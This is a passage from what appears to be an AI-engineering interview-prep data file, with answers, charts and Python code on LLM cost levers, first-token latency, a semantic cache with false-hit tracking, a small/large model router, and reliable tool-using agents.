      fig: { svg: `<svg viewBox="0 0 720 280" role="img" aria-label="Cost per request after each lever, from the measured 429 plus 29 token request"><text class="t-b" x="360" y="22" text-anchor="middle">Cost per request, large model at illustrative $3/$15 per 1M tokens</text><text class="t-s" x="250" y="58" text-anchor="end">measured request (M7 L3)</text><rect class="bar-warn" x="260" y="44" width="300" height="20"/><text class="t-s" x="566" y="58">$0.001722</text><text class="t-s" x="250" y="92" text-anchor="end">trim 3 chunks → 2 (−70 tok)</text><rect class="bar-ai" x="260" y="78" width="263.415" height="20"/><text class="t-s" x="529.415" y="92">$0.001512  (−12%)</text><text class="t-s" x="250" y="126" text-anchor="end">+ route 60% to small model</text><rect class="bar-ai" x="260" y="112" width="118.467" height="20"/><text class="t-s" x="384.467" y="126">$0.000680  (−60%)</text><text class="t-s" x="250" y="160" text-anchor="end">+ 20% exact/FAQ cache hits</text><rect class="bar-ai" x="260" y="146" width="94.7735" height="20"/><text class="t-s" x="360.774" y="160">$0.000544  (−68%)</text><text class="t-s" x="250" y="194" text-anchor="end">+ prompt cache 135-tok prefix</text><rect class="bar-ok" x="260" y="180" width="74.5645" height="20"/><text class="t-s" x="340.564" y="194">$0.000428  (−75%)</text><text class="t-s" x="360" y="232" text-anchor="middle">60% routable and 20% cache hits are assumptions to measure on your traffic; each step needs the eval set.</text></svg>`, cap: "The measured request from AI Module 7, lesson 3, with four levers applied in turn. The routing and cache shares are assumptions; the arithmetic is in the answer." },
      follow: [
        "Which lever first? → Measure first; then usually prompt trimming and exact caching (safe), then routing behind an eval.",
        "How do you attribute cost to teams? → Per-team keys at the gateway, usage logged per request with route and feature (AI Module 7, lesson 2).",
        "Would fine-tuning cut cost? → For a narrow, high-volume task, a fine-tuned small model can replace a large one plus a long prompt; prove it on the eval set first."
      ]
    },
    {
      q: "Cut first-token latency for a chat app",
      l: "scenario",
      src: "LinkedIn · 25 AI engineer problems #7",
      a: `<h4>Short answer</h4>
<p>"Time to first token is network, plus queueing, plus everything before the model call (auth, retrieval, prompt building), plus prefill, the model reading the whole prompt. Prefill grows with prompt length. So I'd measure that breakdown first, then stream, shrink the prompt, cache the static prefix, keep retrieval fast and parallel, and keep batch jobs out of the interactive queue. In our measurements TTFT went from 341 ms at 43 prompt tokens to 15,479 ms at 1,768."</p>
<h4>Full answer</h4>
<p><b>1. Measure where the time goes.</b> Trace one slow request with a span per stage (Module 5, lesson 8). In Module 7, lesson 1's pipeline, everything before the model took 34 ms and the first token arrived at 973 ms; in Module 5's traced RAG request the model call was 82% of 8.5 s. Measure TTFT from the client at p95, not on the server.</p>
<p><b>2. Shrink the prompt.</b> Prefill reads every prompt token before the first output token. Module 7, lesson 5, same model and question:</p>
<div class="tbl"><table><thead><tr><th>Prompt tokens</th><th>TTFT (median of 3)</th><th>Decode tokens/s</th></tr></thead><tbody>
<tr><td>43</td><td>341 ms</td><td>8.3</td></tr><tr><td>392</td><td>3,947 ms</td><td>7.7</td></tr><tr><td>1,768</td><td>15,479 ms</td><td>6.7</td></tr></tbody></table></div>
<p>Cutting the prompt from 1,768 to 392 tokens cut TTFT by 75% on that CPU; decode speed barely moved. Send 3 reranked chunks instead of 10, summarise old chat turns, and remove repeated boilerplate. These are CPU timings from a 0.5B model; a hosted GPU model is far faster, but the shape is the same.</p>
<p><b>3. Cache the static prefix.</b> Put system rules and tool definitions first and keep them byte-identical, so the provider (or your server) can reuse the computed state for that prefix. In Module 2, lesson 9's local test, prefill for a new question with the 583-token policy already processed took 0.38 s instead of 12.87 s.</p>
<p><b>4. Stream.</b> Streaming does not make the first token come sooner, but it makes TTFT the wait the user feels: in Module 2, lesson 4 the first words appeared after 0.431 s of a 35.2 s answer.</p>
<p><b>5. Remove queueing.</b> Separate interactive and batch traffic. If you self-host, batching raises throughput (9.1 → 73.1 tokens/s at batch 16) but slows each request (9.1 → 4.6 tokens/s each), so cap concurrency against a TTFT target (Module 7, lesson 6).</p>
<p><b>6. Smaller work before the model.</b> Run retrieval and history loading in parallel; cache embeddings of frequent queries; answer exact FAQ repeats from a cache in milliseconds.</p>
<p><b>7. Model and region.</b> A smaller model, or one hosted in a nearby region, for routes that allow it. Reasoning models spend time thinking before the first visible token; do not use them on latency-critical routes unless you show progress.</p>
<h4>Trade-offs</h4>
<ul><li><b>Less context vs answer quality:</b> fewer chunks means faster prefill and possibly a missed answer; check recall@k at the new k.</li>
<li><b>Batching vs per-user speed</b> when self-hosting.</li>
<li><b>Smaller model vs quality;</b> route only where evals allow.</li>
<li><b>Prompt caching constrains prompt layout:</b> per-request data must come after the static part.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Confusing TTFT with total time: total ≈ TTFT + (output tokens − 1) ÷ decode speed, so shortening answers helps total time, not TTFT.</li>
<li>Measuring average latency on the server instead of p95 at the client.</li>
<li>Proxies that buffer the stream, so the user sees nothing until the end.</li>
<li>Optimising the 34 ms of application code while the prompt is 1,800 tokens.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 240" role="img" aria-label="Measured time to first token for three prompt sizes"><text class="t-b" x="360" y="22" text-anchor="middle">Time to first token grows with prompt length (Qwen2.5-0.5B, laptop CPU, M7 L5)</text><text class="t-s" x="170" y="59" text-anchor="end">43 prompt tokens</text><rect class="bar-ok" x="180" y="44" width="9.25254" height="22"/><text class="t-s" x="195.253" y="59">341 ms</text><text class="t-s" x="170" y="95" text-anchor="end">392 prompt tokens</text><rect class="bar-ai" x="180" y="80" width="107.096" height="22"/><text class="t-s" x="293.096" y="95">3,947 ms</text><text class="t-s" x="170" y="131" text-anchor="end">1,768 prompt tokens</text><rect class="bar-warn" x="180" y="116" width="420" height="22"/><text class="t-s" x="606" y="131">15,479 ms</text><text class="t-s" x="360" y="182" text-anchor="middle">≈8.8 ms per extra prompt token on this CPU; decode stayed at 6.7–8.3 tokens/s.</text><text class="t-s" x="360" y="200" text-anchor="middle">GPUs are far faster, but the shape transfers: fewer prompt tokens, earlier first token.</text></svg>`, cap: "Measured in AI Module 7, lesson 5 on a laptop CPU: the same question with more pasted context. TTFT grows with prompt length; decode speed hardly changes." },
      follow: [
        "What is a good TTFT target? → Set one per route from user research, for example p95 under 1.5 s for chat, and measure it at the client.",
        "Does speculative decoding help TTFT? → No, it speeds up decode (tokens per second), not prefill.",
        "Where does a long system prompt hurt most? → Every request pays its prefill; prompt caching helps only if the prefix is byte-identical."
      ]
    },
    {
      q: "Design a semantic cache with hit-rate tracking",
      l: "coding",
      src: "LinkedIn · 25 AI engineer problems #8",
      a: `<h4>Short answer</h4>
<p>"Two layers. An exact cache keyed by normalised question text, then a semantic layer that embeds the question and returns a stored answer if the nearest cached question is above a similarity threshold. The semantic layer is only for allow-listed FAQ routes whose answers are the same for everyone, and keys are scoped by tenant, language and document version. Tracking means hit rate and tokens saved, but also false hits, from a reviewed sample, because similarity isn't equivalence: at a 0.8 threshold our cache served 7 answers and 5 were wrong."</p>
<h4>Full answer</h4>
<p><b>The request path.</b> Normalise the question (lower case, strip punctuation and extra spaces) and look it up exactly under its scope; "What time do the gates open?" and "what time do the gates open ?!" are the same key. On a miss, and only if the route is on the semantic allow-list, embed the question (MiniLM, 384 numbers), compare with cached vectors in the same scope, and serve the best match if its cosine similarity is at or above the threshold. Otherwise call the model and store the answer with a time-to-live (TTL).</p>
<p><b>Why scope and allow-lists.</b> "My refund status?" must never be answered from someone else's cache entry, so account-specific routes are exact-only, per user, or uncached. A document-version component in the key means a policy update invalidates every answer built on the old policy.</p>
<p><b>Choosing the threshold.</b> Use labelled pairs from real traffic, not intuition. We loaded Module 7, lesson 4's 16 cached fan questions and queried with the 16 new ones (real MiniLM run; each new question is compared with all 16 cached ones):</p>
<pre class="snip">unit tests passed
threshold 0.9 hits 2 right 1 wrong 1 hit rate 0.125 lookup ms 4.8
threshold 0.8 hits 7 right 2 wrong 5 hit rate 0.438 lookup ms 4.4
threshold 0.7 hits 10 right 4 wrong 6 hit rate 0.625 lookup ms 4.5</pre>
<p>At 0.8 the hit rate is 44%, but 5 of 7 hits were wrong answers. The single highest score in the set, 0.95, was "Is Messi playing tonight?" against "Is Messi playing tomorrow?". No threshold separates good hits from bad on these pairs, which is the real lesson: a semantic cache is only safe on routes where near-duplicates really do share an answer.</p>
<p><b>What to track.</b> Hit rate by layer (exact versus semantic), tokens and money saved (each hit adds the stored request's tokens), lookup latency (about 4.4 ms here including the embedding, on a CPU), and a weekly human review of a sample of semantic hits: new question, cached question, score. The false-hit rate from that review is the number that decides whether the semantic layer stays on.</p>
<p><b>Complexity.</b> The code compares against every cached vector: O(n × d) per lookup, fine for thousands of entries. For millions, use the same approximate index as vector search.</p>
<h4>Trade-offs</h4>
<ul><li><b>Threshold:</b> lower means more savings and more wrong answers served; higher means few hits.</li>
<li><b>Scope granularity:</b> finer scopes are safer and hit less.</li>
<li><b>TTL:</b> long TTLs save more but serve stale answers; tie invalidation to document versions instead of time where you can.</li>
<li><b>Exact caching plus provider prompt caching</b> gives most of the benefit with none of the false-hit risk; start there (Module 7, lesson 4).</li></ul>
<h4>Common mistakes</h4>
<ul><li>Reporting hit rate without a false-hit rate.</li>
<li>A global cache across users or tenants.</li>
<li>Reusing a threshold after changing the embedding model; scores from different models are not comparable.</li>
<li>Letting the cache fail closed: if it is down, call the model.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 250" role="img" aria-label="Hits served correctly and wrongly by the semantic cache at three thresholds"><text class="t-b" x="360" y="22" text-anchor="middle">Our cache on Module 7's 16 labelled fan-question pairs (MiniLM, nearest of all 16)</text><text class="t-s" x="130" y="62" text-anchor="end">threshold 0.9</text><rect class="bar-ok" x="140" y="48" width="30" height="20"/><rect class="bar-warn" x="170" y="48" width="30" height="20"/><text class="t-s" x="206" y="62">2 hits: 1 right, 1 wrong (hit rate 12%)</text><text class="t-s" x="130" y="96" text-anchor="end">threshold 0.8</text><rect class="bar-ok" x="140" y="82" width="60" height="20"/><rect class="bar-warn" x="200" y="82" width="150" height="20"/><text class="t-s" x="356" y="96">7 hits: 2 right, 5 wrong (hit rate 44%)</text><text class="t-s" x="130" y="130" text-anchor="end">threshold 0.7</text><rect class="bar-ok" x="140" y="116" width="120" height="20"/><rect class="bar-warn" x="260" y="116" width="180" height="20"/><text class="t-s" x="446" y="130">10 hits: 4 right, 6 wrong (hit rate 62%)</text><text class="t-s" x="360" y="172" text-anchor="middle">Green = cached answer was correct for the new question; red = wrong answer served.</text><text class="t-s" x="360" y="190" text-anchor="middle">Top false hit, at 0.95: 'Is Messi playing tonight?' vs 'Is Messi playing tomorrow?'</text></svg>`, cap: "Our cache on AI Module 7's 16 labelled pairs. Green hits served the right answer, red hits served a wrong one; every threshold that saves real money also serves wrong answers." },
      code: [
        { t: "semcache.py: exact layer, scoped semantic layer, stats and review log", lang: "Python", src: String.raw`import re
import time
import numpy as np


def normalise(q):
    q = re.sub(r"[^a-z0-9 ]+", " ", q.lower())
    return " ".join(q.split())


class SemanticCache:
    """Exact cache first, then a meaning-based cache for allow-listed routes."""

    def __init__(self, embed, threshold=0.9, ttl_s=3600, semantic_routes=("faq",)):
        self.embed, self.threshold, self.ttl = embed, threshold, ttl_s
        self.semantic_routes = set(semantic_routes)
        self.exact = {}   # (scope, normalised question) -> entry
        self.rows = {}    # scope -> list of entries with a vector
        self.stats = {"exact_hits": 0, "semantic_hits": 0, "misses": 0, "tokens_saved": 0}
        self.review = []  # every semantic hit, for a weekly human check

    def put(self, q, answer, scope, route, tokens, now=None):
        now = time.time() if now is None else now
        e = {"q": q, "answer": answer, "tokens": tokens, "expires": now + self.ttl}
        self.exact[(scope, normalise(q))] = e
        if route in self.semantic_routes:
            e["vec"] = self.embed(q)
            self.rows.setdefault(scope, []).append(e)

    def get(self, q, scope, route, now=None):
        now = time.time() if now is None else now
        e = self.exact.get((scope, normalise(q)))
        if e and e["expires"] > now:
            return self._hit("exact_hits", e, 1.0)
        live = [r for r in self.rows.get(scope, []) if r["expires"] > now]
        if route in self.semantic_routes and live:
            sims = np.stack([r["vec"] for r in live]) @ self.embed(q)
            i = int(sims.argmax())
            if sims[i] >= self.threshold:
                self.review.append({"new": q, "cached": live[i]["q"], "sim": round(float(sims[i]), 3)})
                return self._hit("semantic_hits", live[i], float(sims[i]))
        self.stats["misses"] += 1
        return None

    def _hit(self, kind, e, sim):
        self.stats[kind] += 1
        self.stats["tokens_saved"] += e["tokens"]
        return {"answer": e["answer"], "kind": kind, "sim": round(sim, 3)}

    def hit_rate(self):
        s = self.stats
        total = s["exact_hits"] + s["semantic_hits"] + s["misses"]
        return (s["exact_hits"] + s["semantic_hits"]) / total if total else 0.0` },
        { t: "test_semcache.py: unit tests, then Module 7's 16 real pairs with MiniLM", lang: "Python", src: String.raw`import json
import sys
import time
import numpy as np
from semcache import SemanticCache

SCOPE = ("riverside", "en", "faq-v12")   # tenant, language, document version


def fake_embed(q):
    v = np.zeros(4)
    v[len(q) % 4] = 1.0
    return v


def test_exact_hit_after_normalising():
    c = SemanticCache(fake_embed)
    c.put("What time do the gates open?", "90 minutes before kick-off.", SCOPE, "faq", tokens=458)
    assert c.get("what time do the gates open ?!", SCOPE, "faq")["kind"] == "exact_hits"
    assert c.stats["tokens_saved"] == 458


def test_scope_and_ttl_and_route():
    c = SemanticCache(fake_embed, ttl_s=60)
    c.put("Bag policy?", "Small bags only.", SCOPE, "faq", tokens=400, now=0)
    assert c.get("Bag policy?", ("riverside", "hi", "faq-v12"), "faq", now=1) is None   # other language
    assert c.get("Bag policy?", SCOPE, "faq", now=61) is None                          # expired
    c.put("My refund status?", "Pending.", SCOPE, "account", tokens=400, now=0)
    assert c.get("my refund status", SCOPE, "account", now=1)["kind"] == "exact_hits"
    assert c.get("Status of my refund?", SCOPE, "account", now=1) is None             # never semantic


def run_real_pairs():
    from sentence_transformers import SentenceTransformer
    m = SentenceTransformer("sentence-transformers/all-MiniLM-L6-v2")
    embed = lambda q: m.encode(q, normalize_embeddings=True)
    pairs = json.load(open(sys.argv[1]))["rows"]          # Module 7 lesson 4's 16 labelled pairs
    embed("warm up")
    out = {}
    for th in (0.9, 0.8, 0.7):
        c = SemanticCache(embed, threshold=th)
        for i, p in enumerate(pairs):
            c.put(p["cached"], "answer-%d" % i, SCOPE, "faq", tokens=458)
        right = wrong = 0
        t0 = time.perf_counter()
        for i, p in enumerate(pairs):
            r = c.get(p["new"], SCOPE, "faq")
            if r is None:
                continue
            if r["answer"] == "answer-%d" % i and p["same"] == 1:
                right += 1
            else:
                wrong += 1
        ms = (time.perf_counter() - t0) * 1000 / len(pairs)
        out[str(th)] = {"queries": len(pairs), "hits": right + wrong, "right": right, "wrong": wrong,
                        "hit_rate": round(c.hit_rate(), 3), "tokens_saved": c.stats["tokens_saved"],
                        "ms_per_lookup": round(ms, 1), "review_sample": c.review[:3]}
    return out


if __name__ == "__main__":
    test_exact_hit_after_normalising()
    test_scope_and_ttl_and_route()
    print("unit tests passed")
    res = run_real_pairs()
    for th, r in res.items():
        print("threshold", th, "hits", r["hits"], "right", r["right"], "wrong", r["wrong"],
              "hit rate", r["hit_rate"], "lookup ms", r["ms_per_lookup"])
    json.dump(res, open(sys.argv[2], "w"), indent=1)` }
      ],
      follow: [
        "How would you reduce false hits? → A slot check in code (dates, numbers, team names, home/away must match), measured on a new labelled set you did not tune on.",
        "What if the cache is down? → Fail open: skip it and call the model; alert on the miss spike.",
        "How do you invalidate when a policy changes? → Put the document version in the scope key; a new version means new keys."
      ]
    },
    {
      q: "Route requests between a cheap model and a smart model",
      l: "coding",
      src: "LinkedIn · 25 AI engineer problems #9",
      a: `<h4>Short answer</h4>
<p>"Three layers: cheap rules first (needs tools, very long prompt, high-risk intent → large model), then a learned classifier on the question, here a nearest-neighbour vote over labelled examples, then a cascade: the small model answers and a check in code escalates to the large model if the answer fails. When unsure, route to the large model, because a wrong 'small' costs quality and a wrong 'large' costs cents. I'd tune the router on labelled traffic and report both mistakes separately."</p>
<h4>Full answer</h4>
<p><b>Why route at all.</b> On the measured request from Module 7, lesson 3 the small model costs $0.000144 against $0.001722, about 12 times less. Routing is the biggest cost lever and the biggest quality risk (question 6).</p>
<p><b>Design.</b></p>
<ol><li><b>Rules:</b> needs tools or actions, prompt over a size limit, money or safety intents → large. Rules are free and easy to explain.</li>
<li><b>Classifier:</b> embed the question and take a vote among its 3 nearest labelled examples. Labels come from real traffic: "small" where a small model's answer passed your eval, "large" otherwise.</li>
<li><b>Cascade with a check:</b> run the small model, validate the answer in code (schema, citations present, no "I don't know" on an answerable route), escalate on failure. Each escalation costs one extra small call, so track the escalation rate.</li></ol>
<p><b>A real run.</b> 12 labelled training questions and 16 held-out ones (our labels, illustrative), MiniLM embeddings, two vote thresholds:</p>
<pre class="snip">unit tests passed
min_votes 3 {"confusion": {"small-&gt;small": 3, "small-&gt;large": 5, "large-&gt;small": 0, "large-&gt;large": 8}, "accuracy": 0.6875, "share_small": 0.1875, "saving": 0.172}
   miss: small -&gt; large | knn: 2/3 small | When do gates open for the cup match?
   miss: small -&gt; large | knn: 2/3 small | Where can I park?
   miss: small -&gt; large | knn: 2/3 small | Is there a bag drop?
   miss: small -&gt; large | knn: 1/3 small | How do I change my email address in the app?
   miss: small -&gt; large | knn: 1/3 small | Can I bring my dog?
min_votes 2 {"confusion": {"small-&gt;small": 6, "small-&gt;large": 2, "large-&gt;small": 1, "large-&gt;large": 7}, "accuracy": 0.8125, "share_small": 0.4375, "saving": 0.401}
   miss: small -&gt; large | knn: 1/3 small | How do I change my email address in the app?
   miss: small -&gt; large | knn: 1/3 small | Can I bring my dog?
   miss: large -&gt; small | knn: 2/3 small | The app shows my seat in the West Stand but my email says North Stand. Which is right?</pre>
<p>Requiring 3 of 3 votes sent only 19% of traffic to the small model, but never sent a hard question there: savings 17%. Requiring 2 of 3 sent 44%, saved 40%, and sent one hard question (conflicting seat information between app and email) to the small model. That is the real trade-off: the threshold moves errors between "wasted money" and "worse answer". Twelve examples are far too few; with a few hundred labelled questions per intent the classifier gets much sharper.</p>
<p><b>Measure it as two metrics.</b> Hard questions sent small (quality risk, the one that blocks a launch) and easy questions sent large (money wasted). Re-check after every model change: a new small model may handle more.</p>
<h4>Trade-offs</h4>
<ul><li><b>Classifier before vs cascade after:</b> classifying first adds a little latency to every request; a cascade adds a whole extra model call on escalations.</li>
<li><b>Self-reported confidence</b> from the small model is cheap but poorly calibrated; prefer checks you can compute.</li>
<li><b>Routing by user tier</b> (paying users always large) is a business decision, not a quality one; make it explicit.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Reporting only accuracy, which hides which mistake the router makes.</li>
<li>Defaulting to the small model when unsure.</li>
<li>Training the router on synthetic questions only.</li>
<li>Not logging the route and reason per request, so nobody can explain a bad answer.</li></ul>`,
      fig: { svg: `<svg viewBox="0 0 720 300" role="img" aria-label="Router: rules, then a nearest-neighbour vote, then a cheap model with escalation"><rect class="n" x="14" y="110" width="100" height="56" rx="8"/><text class="t-b" x="64" y="142" text-anchor="middle">Request</text><rect class="n-iq" x="134" y="100" width="150" height="76" rx="8"/><text class="t-b" x="209" y="126" text-anchor="middle">Rules</text><text class="t-s" x="209" y="142" text-anchor="middle">needs tools?</text><text class="t-s" x="209" y="158" text-anchor="middle">prompt &gt; 600 tok?</text><rect class="n-ai" x="304" y="100" width="150" height="76" rx="8"/><text class="t-b" x="379" y="126" text-anchor="middle">kNN vote</text><text class="t-s" x="379" y="142" text-anchor="middle">3 nearest labelled</text><text class="t-s" x="379" y="158" text-anchor="middle">examples (MiniLM)</text><rect class="n-ok" x="484" y="30" width="222" height="66" rx="8"/><text class="t-b" x="595" y="51" text-anchor="middle">Small model</text><text class="t-s" x="595" y="67" text-anchor="middle">then a check in code</text><text class="t-s" x="595" y="83" text-anchor="middle">fail → escalate</text><rect class="n-warn" x="484" y="180" width="222" height="66" rx="8"/><text class="t-b" x="595" y="209" text-anchor="middle">Large model</text><text class="t-s" x="595" y="225" text-anchor="middle">default when unsure</text><path class="ar" d="M 114 138 L 130 138"/><path class="ar" d="M 284 138 L 300 138"/><path class="ar" d="M 454 120 L 480 70"/><path class="ar" d="M 454 156 L 480 206"/><path class="ar-d" d="M 209 176 L 209 213 L 480 213"/><path class="ar-d" d="M 595 96 L 595 176"/><text class="t-s" x="360" y="270" text-anchor="middle">16 held-out questions: 3/3 votes → 19% sent small, 0 hard ones wrongly small, cost −17%;</text><text class="t-s" x="360" y="288" text-anchor="middle">2/3 votes → 44% small, 1 hard one sent small, cost −40% (illustrative prices, M7 L3).</text></svg>`, cap: "Rules, then a nearest-neighbour vote, then the small model with an escalation check. The numbers at the bottom are from our run on 16 held-out questions." },
      code: [
        { t: "router.py: rules, k-nearest-neighbour vote, cascade with escalation", lang: "Python", src: String.raw`import numpy as np


class Router:
    """Rules first, then a nearest-neighbour vote over labelled examples.
    When unsure, send to the large model: a wrong 'small' costs quality, a wrong 'large' costs cents."""

    def __init__(self, embed, examples, k=3, min_votes=3, max_small_tokens=600):
        self.embed, self.k, self.min_votes = embed, k, min_votes
        self.max_small_tokens = max_small_tokens
        self.labels = [lab for _, lab in examples]
        self.vecs = np.stack([embed(t) for t, _ in examples])

    def route(self, q, prompt_tokens=0, needs_tools=False):
        if needs_tools:
            return "large", "rule: needs tools"
        if prompt_tokens > self.max_small_tokens:
            return "large", "rule: long prompt"
        sims = self.vecs @ self.embed(q)
        top = np.argsort(-sims)[: self.k]
        votes = sum(self.labels[i] == "small" for i in top)
        if votes >= self.min_votes:
            return "small", "knn: %d/%d small" % (votes, self.k)
        return "large", "knn: %d/%d small" % (votes, self.k)


def answer(q, router, small, large, check, **ctx):
    """Cascade: try the cheap model, escalate if its answer fails a check in code."""
    model, reason = router.route(q, **ctx)
    if model == "small":
        a = small(q)
        if check(a):
            return a, "small", reason
        reason += "; escalated: small answer failed check"
    return large(q), "large", reason` },
        { t: "test_router.py: unit test, then 16 held-out questions at two vote thresholds", lang: "Python", src: String.raw`import json
import sys
import numpy as np
from router import Router, answer

# Labels are our own judgement (illustrative): "small" = a one-fact FAQ answerable from one document,
# "large" = needs reasoning over several facts, a judgement call, or careful wording.
TRAIN = [
    ("What time do the gates open?", "small"), ("Where is the North Stand entrance?", "small"),
    ("How much is parking at Car Park P1?", "small"), ("Is the stadium cashless?", "small"),
    ("Can I bring a small bag?", "small"), ("How do I reset my app password?", "small"),
    ("I was charged twice and the app shows no ticket, what happened and what will you do?", "large"),
    ("Compare the Gold and Silver season tickets for a family of four who miss three games.", "large"),
    ("My match was postponed, I can't make the new date and I bought hospitality. What are my options?", "large"),
    ("Write a complaint summary of this conversation for the ticket office.", "large"),
    ("Is it cheaper to take the shuttle or park if we are four people and need the accessible entrance?", "large"),
    ("Explain why my refund was smaller than what I paid.", "large"),
]
TEST = [
    ("When do gates open for the cup match?", "small"), ("Where can I park?", "small"),
    ("Do kiosks take cash?", "small"), ("Is there a bag drop?", "small"),
    ("How do I change my email address in the app?", "small"), ("What is the Wi-Fi network called?", "small"),
    ("Can I bring my dog?", "small"), ("Where is the club shop?", "small"),
    ("I bought two tickets, one for my son who is now ill. Can I transfer one and refund the other?", "large"),
    ("Why did I get charged a booking fee on a cancelled match refund?", "large"),
    ("Plan the cheapest way for a group of six to attend three home games in December.", "large"),
    ("Summarise this angry email from a supporter and draft a polite reply.", "large"),
    ("My season ticket card stopped working and I missed kick-off; I want compensation.", "large"),
    ("Which is better value for a student, a season ticket or buying ten single tickets?", "large"),
    ("The app shows my seat in the West Stand but my email says North Stand. Which is right?", "large"),
    ("Can you explain the difference between a postponed and an abandoned match for refunds?", "large"),
]


def fake_embed(q):
    return np.array([1.0, 0.0]) if len(q) < 40 else np.array([0.0, 1.0])


def test_rules_and_cascade():
    r = Router(fake_embed, [("short q", "small")] * 3 + [("a much longer question that needs a lot of thought", "large")] * 3)
    assert r.route("short q", needs_tools=True)[0] == "large"
    assert r.route("short q", prompt_tokens=5000)[0] == "large"
    assert r.route("tiny")[0] == "small"
    out = answer("tiny", r, small=lambda q: "I don't know", large=lambda q: "Gates open 90 min before.",
                 check=lambda a: "don't know" not in a)
    assert out[1] == "large" and "escalated" in out[2]


if __name__ == "__main__":
    test_rules_and_cascade()
    print("unit tests passed")
    from sentence_transformers import SentenceTransformer
    m = SentenceTransformer("sentence-transformers/all-MiniLM-L6-v2")
    embed = lambda q: m.encode(q, normalize_embeddings=True)
    costs = json.load(open(sys.argv[1]))["per_request"]      # Module 7 lesson 3, illustrative prices
    big, small = costs["large"]["usd"], costs["small"]["usd"]
    res = {}
    for min_votes in (3, 2):
        r = Router(embed, TRAIN, min_votes=min_votes)
        rows, conf = [], {"small->small": 0, "small->large": 0, "large->small": 0, "large->large": 0}
        for q, want in TEST:
            got, why = r.route(q)
            conf[want + "->" + got] += 1
            rows.append({"q": q, "want": want, "got": got, "why": why})
        n_small = conf["small->small"] + conf["large->small"]
        routed = n_small * small + (len(TEST) - n_small) * big
        res[str(min_votes)] = {"confusion": conf, "accuracy": (conf["small->small"] + conf["large->large"]) / len(TEST),
                               "share_small": n_small / len(TEST), "saving": round(1 - routed / (len(TEST) * big), 3),
                               "rows": rows}
        print("min_votes", min_votes, json.dumps({k: v for k, v in res[str(min_votes)].items() if k != "rows"}))
        for x in rows:
            if x["want"] != x["got"]:
                print("   miss:", x["want"], "->", x["got"], "|", x["why"], "|", x["q"])
    json.dump(res, open(sys.argv[2], "w"), indent=1)` }
      ],
      follow: [
        "Where does the router live? → In the gateway, so every app gets it and every decision is logged with the request (AI Module 7, lesson 2).",
        "How do you get labels? → Run both models on a sample of real traffic, grade both, label 'small' where the small answer passed.",
        "What about latency? → The vote is one embedding plus a dot product, a few milliseconds; the cascade's extra call is the real cost."
      ]
    },
    {
      q: "Build an agent that uses tools reliably",
      l: "system design",
      src: "LinkedIn · 25 AI engineer problems #10",
      a: `<h4>Short answer</h4>
<p>"Reliability comes from the code around the model, in layers. Use a fixed workflow wherever the steps are known; design task-shaped tools with strict argument schemas; run a traced loop with step limits, budgets and a no-progress detector; and put every write behind validation, a provenance check that ids and amounts came from real tool results, a risk-based approval gate and an idempotency key. Then prove it with a task set scored on the backend's end state. In a small experiment that took the same model from 3 of 6 tasks with one wrong refund to 5 of 6 with none."</p>
<h4>Full answer</h4>
<p><b>The loop.</b> An agent is a loop: the model picks a tool and arguments, your code validates and runs it, the result goes back into the conversation, and the model decides the next step until it answers in text or a limit stops it (Module 6, lesson 1). The model never executes anything itself; your code does, which is where reliability lives.</p>
<p><b>1. Workflow or agent?</b> If you can draw the flowchart, code it. Use the model only for decisions that depend on what it finds (Module 6, lesson 3).</p>
<p><b>2. Tools shaped for the task.</b> In Module 6, lesson 2, with two chained tools (<code>get_fixture</code> then <code>get_ticket_price</code>) the small model passed a team name as a match id and invented <code>HILLFORD_TOWN_04</code>; with one task-shaped tool, <code>get_next_match_price(team, section)</code>, it answered ₹800 correctly. Same model, same question. Use enums and patterns on arguments, say where each value comes from, and return errors that tell the model what to do next.</p>
<p><b>3. Validate every call.</b> Schema first, then business rules, then provenance: an id or amount must have appeared in an earlier tool result. In Module 6, lesson 5 the model refunded ₹500 on a ₹1,800 booking without looking it up; a provenance check blocks exactly that.</p>
<p><b>4. Guard writes.</b> Approval for risky actions (for example refunds over ₹1,000), and an idempotency key generated by your runtime, such as <code>refund:BK-7781:1800</code>. In Module 6, lesson 7 a lost response plus an automatic retry paid the same ₹1,800 refund twice; the key makes the payment service recognise the retry. Confirm to the user from the ledger, not from the model's sentence.</p>
<p><b>5. Stop rules.</b> Step limit, token and money budgets per run, timeouts per tool, and a no-progress detector (question 11).</p>
<p><b>6. Prove it.</b> A task set where each check reads the backend: "the ledger shows exactly one ₹1,800 refund for BK-7781", "no price stated for an unknown team". Count wrong actions separately, with a target of zero. Module 6, lesson 10:</p>
<div class="tbl"><table><thead><tr><th>Version</th><th>Tasks passed</th><th>Wrong actions</th></tr></thead><tbody>
<tr><td>Naive: original tools, no system prompt, no guards</td><td>3 / 6</td><td>1</td></tr>
<tr><td>Guarded: task-shaped tools, enums, prompt, limits, validation, approval, idempotency</td><td>5 / 6</td><td>0</td></tr></tbody></table></div>
<p>Six tasks is a demonstration, not a benchmark; in production you want hundreds, run on every change in CI.</p>
<h4>Trade-offs</h4>
<ul><li><b>Workflow vs agent:</b> a workflow is predictable and cheap; an agent handles surprises at the cost of more tokens and more failure modes.</li>
<li><b>Approval gates vs automation:</b> safer, slower; set thresholds from risk and raise them as metrics justify.</li>
<li><b>Few broad tools vs many narrow ones:</b> narrow tools are easier to validate but a long tool list confuses small models.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Trusting the model's final message ("refund processed") instead of backend state.</li>
<li>Retries without idempotency keys on side-effecting tools.</li>
<li>No step limit or budget from day one.</li>
<li>Evaluating only the final text, never the trajectory or the end state.</li></ul>`,
